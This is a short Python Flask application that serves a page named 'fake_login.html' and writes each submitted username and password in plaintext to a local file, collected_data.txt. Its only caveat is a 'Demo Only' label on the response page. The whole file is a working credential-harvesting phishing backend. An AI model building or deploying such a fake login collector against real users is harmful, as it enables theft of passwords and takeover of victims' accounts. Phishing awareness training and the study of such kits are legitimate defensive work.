from flask import Flask, render_template, request

app = Flask(__name__)

@app.route('/')
def home():
    return render_template('fake_login.html')

@app.route('/submit', methods=['POST'])
def submit():
    username = request.form.get('username')
    password = request.form.get('password')

    with open("collected_data.txt", "a") as f:
        f.write(f"{username} | {password}\n")

    return "<h2>Submission received (Demo Only)</h2>"

if __name__ == "__main__":
    app.run(debug=True)
